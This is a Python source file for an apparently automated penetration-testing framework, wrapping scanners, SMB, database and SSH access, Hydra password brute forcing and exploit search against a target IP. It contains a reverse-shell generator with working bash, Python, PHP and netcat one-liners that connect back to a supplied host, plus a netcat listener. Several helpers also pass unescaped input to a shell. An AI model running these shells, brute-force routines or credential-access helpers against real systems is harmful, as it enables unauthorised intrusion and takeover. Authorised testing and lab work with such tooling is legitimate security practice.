#!/usr/bin/env python3
"""
Tool Executor Module
Provides a unified interface for executing security tools and capturing results
"""

import subprocess
import json
import os
import re
import socket
from typing import Dict, List, Optional, Any, Tuple
from datetime import datetime


class ToolExecutor:
    """Execute security tools and parse their results"""
    
    def __init__(self, target_ip: str, verbose: bool = False, timeout: int = 120):
        self.target_ip = target_ip
        self.verbose = verbose
        self.default_timeout = timeout
        self.execution_log = []
        self.results_cache = {}
        
    def execute(self, command: List[str], timeout: int = None, 
                capture_stderr: bool = False, shell: bool = False) -> Dict[str, Any]:
        """
        Execute a command and return structured result
        """
        timeout = timeout or self.default_timeout
        start_time = datetime.now()
        
        result = {
            'command': ' '.join(command) if isinstance(command, list) else command,
            'start_time': start_time.isoformat(),
            'success': False,
            'stdout': '',
            'stderr': '',
            'returncode': -1,
            'duration': 0,
            'error': None
        }
        
        try:
            if shell:
                proc = subprocess.run(
                    command,
                    shell=True,
                    capture_output=True,
                    text=True,
                    timeout=timeout
                )
            else:
                proc = subprocess.run(
                    command,
                    capture_output=True,
                    text=True,
                    timeout=timeout
                )
            
            result['stdout'] = proc.stdout
            result['stderr'] = proc.stderr if capture_stderr else ''
            result['returncode'] = proc.returncode
            result['success'] = proc.returncode == 0
            
        except subprocess.TimeoutExpired as e:
            result['error'] = f"Command timed out after {timeout}s"
            result['stdout'] = e.stdout.decode() if e.stdout else ''
            result['stderr'] = e.stderr.decode() if e.stderr else ''
        except FileNotFoundError as e:
            result['error'] = f"Command not found: {command[0] if isinstance(command, list) else command.split()[0]}"
        except Exception as e:
            result['error'] = str(e)
        
        result['duration'] = (datetime.now() - start_time).total_seconds()
        result['end_time'] = datetime.now().isoformat()
        
        # Log execution
        self.execution_log.append(result)
        
        return result
    
    # ==================== Network Tools ====================
    
    def nmap_scan(self, ports: str = None, scan_type: str = "fast") -> Dict[str, Any]:
        """
        Perform nmap scan with various profiles
        """
        if ports is None:
            ports = "1-65535" if scan_type == "full" else "21,22,23,25,53,80,110,139,143,443,445,993,995,3306,3389,5432,5900,6379,8080,8443"
        
        cmd_map = {
            "fast": ['-sS', '-T4', '--top-ports', '1000'],
            "full": ['-sS', '-T4', '-p', ports],
            "version": ['-sV', '-sC', '-O', '-p', ports],
            "vuln": ['--script', 'vuln', '-p', ports],
            "udp": ['-sU', '--top-ports', '100']
        }
        
        base_cmd = ['nmap'] + cmd_map.get(scan_type, cmd_map['fast']) + ['-oX', '-', self.target_ip]
        return self.execute(base_cmd, timeout=600)
    
    def nmap_xml_parse(self, xml_content: str) -> List[Dict[str, Any]]:
        """Parse nmap XML output"""
        import xml.etree.ElementTree as ET
        
        open_ports = []
        try:
            root = ET.fromstring(xml_content)
            for port in root.findall('.//port'):
                state = port.find('state')
                if state is not None and state.get('state') == 'open':
                    port_id = int(port.get('portid'))
                    protocol = port.get('protocol', 'tcp')
                    
                    service_info = {
                        'port': port_id,
                        'protocol': protocol,
                        'service': '',
                        'version': '',
                        'scripts': []
                    }
                    
                    service = port.find('service')
                    if service is not None:
                        service_info['service'] = service.get('name', '')
                        service_info['version'] = ' '.join([
                            service.get('product', ''),
                            service.get('version', ''),
                            service.get('extrainfo', '')
                        ]).strip()
                    
                    for script in port.findall('.//script'):
                        service_info['scripts'].append({
                            'id': script.get('id', ''),
                            'output': script.get('output', '')
                        })
                    
                    open_ports.append(service_info)
        except ET.ParseError:
            pass
        
        return open_ports
    
    def nmap_service_scan(self, ports: List[int]) -> Dict[str, Any]:
        """Detailed service enumeration on specific ports"""
        if not ports:
            return {'error': 'No ports specified'}
        
        ports_str = ','.join(map(str, ports))
        cmd = ['nmap', '-sV', '-sC', '-O', '--version-intensity', '5', 
               '-p', ports_str, '-oX', '-', self.target_ip]
        return self.execute(cmd, timeout=600)
    
    def nikto_scan(self, port: int, ssl: bool = False) -> Dict[str, Any]:
        """Run Nikto web vulnerability scan"""
        cmd = ['nikto', '-h', self.target_ip, '-p', str(port), 
               '-timeout', '30', '-maxtime', '300']
        if ssl:
            cmd.insert(3, '-ssl')
        else:
            cmd.insert(3, '-nossl')
        return self.execute(cmd, timeout=600)
    
    def gobuster_scan(self, url: str, wordlist: str = None, extensions: str = None) -> Dict[str, Any]:
        """Run Gobuster directory brute-force"""
        if wordlist is None:
            wordlist = '/usr/share/wordlists/dirb/common.txt'
        
        cmd = ['gobuster', 'dir', '-u', url, '-w', wordlist, 
               '-t', '50', '--timeout', '10s', '-q']
        
        if extensions:
            cmd.extend(['-x', extensions])
        
        return self.execute(cmd, timeout=600)
    
    # ==================== SMB/CIFS Tools ====================
    
    def smb_enum_shares(self, username: str = "", password: str = "") -> Dict[str, Any]:
        """Enumerate SMB shares"""
        if not username:
            cmd = ['smbclient', '-L', self.target_ip, '-N']
        else:
            cmd = ['smbclient', '-L', self.target_ip, '-U', f"{username}%{password}"]
        return self.execute(cmd, timeout=60)
    
    def smb_list_share(self, share: str, username: str = "", password: str = "") -> Dict[str, Any]:
        """List contents of an SMB share"""
        if not username:
            cmd = ['smbclient', f'//{self.target_ip}/{share}', '-N', '-c', 'ls']
        else:
            cmd = ['smbclient', f'//{self.target_ip}/{share}', 
                   '-U', f"{username}%{password}", '-c', 'ls']
        return self.execute(cmd, timeout=60)
    
    def smb_download(self, share: str, remote_path: str, local_path: str, 
                     username: str = "", password: str = "") -> Dict[str, Any]:
        """Download file from SMB share"""
        if not username:
            cmd = ['smbclient', f'//{self.target_ip}/{share}', '-N', 
                   '-c', f'get {remote_path} {local_path}']
        else:
            cmd = ['smbclient', f'//{self.target_ip}/{share}',
                   '-U', f"{username}%{password}",
                   '-c', f'get {remote_path} {local_path}']
        return self.execute(cmd, timeout=120)
    
    def enum4linux(self) -> Dict[str, Any]:
        """Run enum4linux for SMB enumeration"""
        cmd = ['enum4linux', '-a', self.target_ip]
        return self.execute(cmd, timeout=120)
    
    # ==================== HTTP/HTTPS Tools ====================
    
    def http_get(self, url: str, headers: Dict = None, timeout: int = 30) -> Dict[str, Any]:
        """Make HTTP GET request"""
        import requests
        result = {
            'command': f'GET {url}',
            'success': False,
            'status_code': None,
            'headers': {},
            'body': '',
            'error': None
        }
        
        try:
            resp = requests.get(url, headers=headers, timeout=timeout, verify=False)
            result['status_code'] = resp.status_code
            result['headers'] = dict(resp.headers)
            result['body'] = resp.text
            result['success'] = True
        except requests.exceptions.RequestException as e:
            result['error'] = str(e)
        
        self.execution_log.append(result)
        return result
    
    def http_post(self, url: str, data: Dict, headers: Dict = None, timeout: int = 30) -> Dict[str, Any]:
        """Make HTTP POST request"""
        import requests
        result = {
            'command': f'POST {url}',
            'success': False,
            'status_code': None,
            'headers': {},
            'body': '',
            'error': None
        }
        
        try:
            resp = requests.post(url, data=data, headers=headers, timeout=timeout, verify=False)
            result['status_code'] = resp.status_code
            result['headers'] = dict(resp.headers)
            result['body'] = resp.text
            result['success'] = True
        except requests.exceptions.RequestException as e:
            result['error'] = str(e)
        
        self.execution_log.append(result)
        return result
    
    def curl_fetch(self, url: str, ssl: bool = True, timeout: int = 30) -> Dict[str, Any]:
        """Fetch URL using curl"""
        cmd = ['curl', '-s', '-k', '--connect-timeout', str(timeout), url]
        if not ssl:
            cmd.insert(2, '--insecure')
        return self.execute(cmd, timeout=timeout)
    
    def curl_headers(self, url: str, ssl: bool = True) -> Dict[str, Any]:
        """Get HTTP headers"""
        cmd = ['curl', '-s', '-k', '-I', '--connect-timeout', '10', url]
        return self.execute(cmd, timeout=30)
    
    def directory_bruteforce(self, base_url: str, wordlist: List[str] = None) -> List[Dict]:
        """Brute force directories on web server"""
        if wordlist is None:
            wordlist = [
                '/', '/admin', '/administrator', '/login', '/wp-admin',
                '/wp-login.php', '/phpmyadmin', '/pma', '/backup', '/config',
                '/.git', '/.env', '/api', '/v1', '/api/v1', '/console',
                '/debug', '/dev', '/test', '/shell', '/cmd', '/command'
            ]
        
        results = []
        for directory in wordlist:
            url = f"{base_url.rstrip('/')}{directory}"
            result = self.curl_headers(url)
            
            # Parse status code from output
            status_match = re.search(r'HTTP/[\d.]+\s+(\d+)', result.get('stdout', ''))
            if status_match:
                status = int(status_match.group(1))
                if status in [200, 301, 302, 403]:
                    results.append({
                        'url': url,
                        'status': status,
                        'found': True
                    })
        
        return results
    
    # ==================== Database Tools ====================
    
    def mysql_connect(self, username: str = "root", password: str = "", 
                      database: str = None) -> Dict[str, Any]:
        """Connect to MySQL and test access"""
        cmd = ['mysql', '-h', self.target_ip, '-u', username]
        if password:
            cmd.extend(['-p' + password])
        if database:
            cmd.extend(['-D', database])
        cmd.extend(['-e', 'SELECT 1;', '-s', '-N'])
        
        return self.execute(cmd, timeout=30)
    
    def mysql_query(self, query: str, username: str = "root", 
                    password: str = "") -> Dict[str, Any]:
        """Execute MySQL query"""
        cmd = ['mysql', '-h', self.target_ip, '-u', username]
        if password:
            cmd.extend(['-p' + password])
        cmd.extend(['-e', query, '-s', '-N'])
        
        return self.execute(cmd, timeout=60)
    
    def redis_info(self) -> Dict[str, Any]:
        """Get Redis INFO"""
        cmd = ['redis-cli', '-h', self.target_ip, 'INFO']
        return self.execute(cmd, timeout=30)
    
    def redis_keys(self) -> Dict[str, Any]:
        """List Redis keys"""
        cmd = ['redis-cli', '-h', self.target_ip, 'KEYS', '*']
        return self.execute(cmd, timeout=30)
    
    def redis_get(self, key: str) -> Dict[str, Any]:
        """Get Redis key value"""
        cmd = ['redis-cli', '-h', self.target_ip, 'GET', key]
        return self.execute(cmd, timeout=30)
    
    # ==================== FTP Tools ====================
    
    def ftp_anonymous_check(self) -> Dict[str, Any]:
        """Check for anonymous FTP access"""
        cmd = ['curl', '-s', f'ftp://{self.target_ip}/', '--connect-timeout', '10']
        return self.execute(cmd, timeout=30)
    
    def ftp_list(self, username: str = "anonymous", password: str = "anonymous@") -> Dict[str, Any]:
        """List FTP directory contents"""
        cmd = ['curl', '-s', f'ftp://{username}:{password}@{self.target_ip}/']
        return self.execute(cmd, timeout=30)
    
    # ==================== SSH Tools ====================
    
    def ssh_banner(self) -> Dict[str, Any]:
        """Get SSH banner"""
        cmd = ['ssh', '-v', '-o', 'ConnectTimeout=5', 
               '-o', 'BatchMode=yes', f'@{self.target_ip}']
        return self.execute(cmd, timeout=30, capture_stderr=True)
    
    def ssh_connect(self, username: str, password: str = None, 
                    key_file: str = None, command: str = "id") -> Dict[str, Any]:
        """Attempt SSH connection"""
        cmd = ['ssh', '-o', 'StrictHostKeyChecking=no',
               '-o', 'ConnectTimeout=10']
        
        if password:
            cmd = ['sshpass', '-p', password] + cmd
        
        if key_file:
            cmd.extend(['-i', key_file])
        
        cmd.extend([f'{username}@{self.target_ip}', command])
        
        return self.execute(cmd, timeout=30)
    
    # ==================== SNMP Tools ====================
    
    def snmp_walk(self, community: str = "public", oid: str = "1.3.6.1.2.1.1") -> Dict[str, Any]:
        """SNMP walk"""
        cmd = ['snmpwalk', '-v2c', '-c', community, self.target_ip, 
               oid, '-O', 'U', '-t', '5']
        return self.execute(cmd, timeout=30)
    
    # ==================== NFS Tools ====================
    
    def nfs_showmount(self) -> Dict[str, Any]:
        """Show NFS exports"""
        cmd = ['showmount', '-e', self.target_ip]
        return self.execute(cmd, timeout=30)
    
    # ==================== RPC Tools ====================
    
    def rpcinfo(self) -> Dict[str, Any]:
        """RPC info"""
        cmd = ['rpcinfo', '-p', self.target_ip]
        return self.execute(cmd, timeout=30)
    
    # ==================== RDP Tools ====================
    
    def rdp_check(self, username: str = "", password: str = "") -> Dict[str, Any]:
        """Check RDP access"""
        cmd = ['xfreerdp', '/v:' + self.target_ip, '/cert:ignore', 
               '/u:' + username, '/p:' + password, '+auth-only', 
               '/timeout:5000']
        return self.execute(cmd, timeout=30)
    
    # ==================== File Operations ====================
    
    def file_read(self, filepath: str, access_method: str = "local") -> Dict[str, Any]:
        """Read file content"""
        if access_method == "local":
            cmd = ['cat', filepath]
            return self.execute(cmd, timeout=10)
        elif access_method.startswith("ssh"):
            # ssh:username:password format
            parts = access_method.split(":")
            if len(parts) >= 3:
                username = parts[1]
                password = parts[2]
                cmd = ['sshpass', '-p', password, 'ssh', 
                       '-o', 'StrictHostKeyChecking=no',
                       f'{username}@{self.target_ip}', f'cat {filepath}']
                return self.execute(cmd, timeout=30)
        
        return {'error': f'Unknown access method: {access_method}'}
    
    def file_search(self, pattern: str, path: str = "/", access_method: str = "local") -> Dict[str, Any]:
        """Search for files matching pattern"""
        if access_method == "local":
            cmd = ['find', path, '-name', pattern, '2>/dev/null']
            return self.execute(cmd, shell=True, timeout=60)
        elif access_method.startswith("ssh"):
            parts = access_method.split(":")
            if len(parts) >= 3:
                username = parts[1]
                password = parts[2]
                cmd = ['sshpass', '-p', password, 'ssh',
                       '-o', 'StrictHostKeyChecking=no',
                       f'{username}@{self.target_ip}', 
                       f'find {path} -name "{pattern}" 2>/dev/null']
                return self.execute(cmd, shell=True, timeout=60)
        
        return {'error': f'Unknown access method: {access_method}'}
    
    # ==================== Reverse Shell Helpers ====================
    
    def setup_listener(self, port: int) -> subprocess.Popen:
        """Start a netcat listener for reverse shell"""
        cmd = ['nc', '-lvnp', str(port)]
        return subprocess.Popen(cmd, stdin=subprocess.PIPE, 
                                stdout=subprocess.PIPE, 
                                stderr=subprocess.PIPE)
    
    def generate_reverse_shell(self, shell_type: str = "bash", 
                                ip: str = None, port: int = 4444) -> str:
        """Generate reverse shell command"""
        ip = ip or self.target_ip  # Usually should be attacker IP
        
        shells = {
            "bash": f"bash -i >& /dev/tcp/{ip}/{port} 0>&1",
            "python": f"""python -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("{ip}",{port}));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call(["/bin/sh","-i"]);'""",
            "php": f"""php -r '$sock=fsockopen("{ip}",{port});exec("/bin/sh -i <&3 >&3 2>&3");'""",
            "nc": f"rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc {ip} {port} >/tmp/f",
            "nc_easy": f"nc -e /bin/sh {ip} {port}",
        }
        
        return shells.get(shell_type, shells['bash'])
    
    # ==================== Encoding/Decoding ====================
    
    def base64_encode(self, text: str) -> str:
        """Base64 encode text"""
        import base64
        return base64.b64encode(text.encode()).decode()
    
    def base64_decode(self, text: str) -> str:
        """Base64 decode text"""
        import base64
        try:
            return base64.b64decode(text).decode()
        except:
            return text
    
    def url_encode(self, text: str) -> str:
        """URL encode text"""
        from urllib.parse import quote
        return quote(text)
    
    def url_decode(self, text: str) -> str:
        """URL decode text"""
        from urllib.parse import unquote
        return unquote(text)
    
    # ==================== Password Utilities ====================
    
    def hydra_run(self, service: str, username: str, 
                  password_file: str, port: int = None) -> Dict[str, Any]:
        """Run Hydra brute force"""
        cmd = ['hydra', '-l', username, '-P', password_file]
        
        if port:
            cmd.extend(['-s', str(port)])
        
        cmd.extend([self.target_ip, service])
        
        return self.execute(cmd, timeout=3600)
    
    # ==================== Searchsploit Integration ====================
    
    def searchsploit(self, query: str) -> Dict[str, Any]:
        """Search exploit database"""
        cmd = ['searchsploit', query, '--json']
        return self.execute(cmd, timeout=30)
    
    def searchsploit_parse(self, output: str) -> List[Dict]:
        """Parse searchsploit JSON output"""
        try:
            data = json.loads(output)
            return data.get('RESULTS_EXPLOIT', [])
        except:
            return []
    
    # ==================== Helper Methods ====================
    
    def check_tool(self, tool_name: str) -> bool:
        """Check if a tool is installed"""
        result = self.execute(['which', tool_name])
        return result['success']
    
    def get_installed_tools(self) -> List[str]:
        """Get list of installed security tools"""
        tools = [
            'nmap', 'nikto', 'gobuster', 'smbclient', 'enum4linux',
            'snmpwalk', 'mysql', 'redis-cli', 'sshpass', 'hydra',
            'searchsploit', 'rpcinfo', 'showmount', 'xfreerdp'
        ]
        
        installed = []
        for tool in tools:
            if self.check_tool(tool):
                installed.append(tool)
        
        return installed
    
    def get_execution_summary(self) -> Dict[str, Any]:
        """Get summary of all executed commands"""
        return {
            'total_commands': len(self.execution_log),
            'successful': len([e for e in self.execution_log if e.get('success')]),
            'failed': len([e for e in self.execution_log if not e.get('success')]),
            'total_duration': sum(e.get('duration', 0) for e in self.execution_log),
            'executions': self.execution_log
        }